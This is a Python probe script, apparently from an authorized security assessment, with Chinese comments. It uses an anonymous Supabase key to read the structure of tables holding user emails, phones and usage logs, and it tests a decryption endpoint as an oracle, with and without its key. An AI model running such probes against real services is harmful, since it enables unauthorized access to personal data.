"""二期匿名聚焦跟进 C：解密 Oracle 判定点迭代 + 敏感表结构取证（仅键名/类型/长度）。"""
from __future__ import annotations

import json
import secrets
import urllib.error
import urllib.request

from ke_round2_lib import (
    APP_ID, APP_MOMA, ProbeClient, envelope_key, extract_anon_apikey,
    redact_headers, redact_url, structure_only,
)

VIEWPOINT = "office-workstation (viewpoint B; anonymous plane, focused follow-up C)"


def main() -> int:
    apikey = extract_anon_apikey()
    supa = f"{APP_MOMA}/falcon/supabase-volc/{APP_ID}/rest/v1"
    cli = ProbeClient(VIEWPOINT)
    findings: dict[str, object] = {}

    # ---------- 敏感表只读结构（limit=1，不落值） ----------
    for item, path in [
        ("KE21-struct-users", "/users?select=user_id,user_name,user_email,phone,ucid,org_name&limit=1"),
        ("KE21-struct-usage-logs",
         "/usage_logs?select=id,user_id,user_name,property_title,prompt_template_name&limit=1"),
        ("KE21-struct-policy-news", "/policy_news?select=id,title,source,city&limit=1"),
    ]:
        url = supa + path
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0",
                                                    "apikey": apikey, "Accept": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=20) as r:
                raw = r.read()
                status, hdrs = r.status, dict(r.headers)
        except urllib.error.HTTPError as e:
            raw = e.read()
            status, hdrs = e.code, dict(e.headers or {})
        parsed = None
        try:
            parsed = json.loads(raw.decode("utf-8"))
        except Exception:  # noqa: BLE001
            pass
        rec = {"item": item, "method": "GET", "url": redact_url(url), "http": status,
               "body_len": len(raw), "response_headers": redact_headers(hdrs),
               "structure": structure_only(parsed)}
        cli.ledger.append(rec)
        findings[item] = {"http": status, "body_len": len(raw), "structure": rec["structure"]}

    # ---------- 解密 Oracle：list[dict] 形态迭代 ----------
    decrypt_url = f"{APP_MOMA}/falcon/supabase-crypto/decrypt"
    nonce = secrets.token_bytes(12)
    envelope = "\\x" + (nonce + secrets.token_bytes(32)).hex()
    shapes = [
        ("rows-list-one-dict", {"chat_id": APP_ID, "table_name": "prompts",
                                "rows": [{"content": envelope}], "columns": None}),
        ("rows-list-dict-with-id", {"chat_id": APP_ID, "table_name": "prompts",
                                    "rows": [{"id": "00000000-0000-0000-0000-000000000000",
                                              "content": envelope}], "columns": None}),
        ("rows-bad-table", {"chat_id": APP_ID, "table_name": "round2_nonexistent_table",
                            "rows": [{"content": envelope}], "columns": None}),
    ]
    for name, payload in shapes:
        body = json.dumps(payload).encode()
        cli.post(f"KE25-{name}", decrypt_url, body,
                 headers={"Content-Type": "application/json", "X-Envelope-Key": envelope_key()})
    # 同一合法形态但不带 Envelope-Key，观察鉴权/处理差异
    cli.post("KE25-rows-list-one-dict-no-key", decrypt_url,
             json.dumps(shapes[0][1]).encode(),
             headers={"Content-Type": "application/json"})

    path = cli.save("round2-anon-followup-c-2026-11-23.json", "M1-KE21/KE25-followup-c", findings)
    print(json.dumps({"evidence": str(path), "requests": len(cli.ledger)}, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
